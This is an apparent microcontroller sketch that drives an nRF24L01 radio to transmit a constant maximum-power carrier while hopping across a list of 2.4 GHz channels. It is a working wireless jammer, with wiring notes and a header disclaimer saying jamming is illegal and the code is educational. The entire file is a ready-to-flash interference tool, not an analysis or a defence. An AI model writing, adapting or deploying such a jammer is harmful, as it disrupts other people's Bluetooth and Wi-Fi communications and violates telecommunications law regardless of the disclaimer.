 /*
 * WARNING: Jamming is illegal in most countries. 
 * This code is for educational purposes only. 
 * Do not use this code for illegal activities. 
 * Unauthorized jamming can result in severe penalties, including fines and imprisonment.
 * For more information on regulations, refer to local laws and telecommunications authorities.
 * DISCLAIMER: The author does not take responsibility for any illegal or harmful use of this code.
 */
 
 
 
 
  /*
 nrf24   esp

 1 (VCC)	3.3V
 2 (GND)	GND
 3 (CE)     4
 4 (CSN)    5
 5 (MOSI)  11
 6 (SCK)   12
 7 (MISO)  13
 */

 #include "RF24.h"

 
 RF24 radio(4, 5, 16000000);
 byte hopping_channel[] = { 32, 34, 46, 48, 50, 52, 0, 1, 2, 4, 6, 8, 22, 24, 26, 28, 30, 74, 76, 78, 80, 82, 84, 86 };
 
 
 byte ptr_hop = 0;
 
 void setup(void) {
   Serial.begin(115200);
   RF();
 }
 void RF() {
   radio.begin();
   radio.startConstCarrier(RF24_PA_MAX, 45);
   radio.setDataRate(RF24_2MBPS);
 }
 
 
 void loop(void) {
 
 
   ptr_hop++;
   if (ptr_hop >= sizeof(hopping_channel)) ptr_hop = 0;  
   radio.setChannel(hopping_channel[ptr_hop]);   
 }
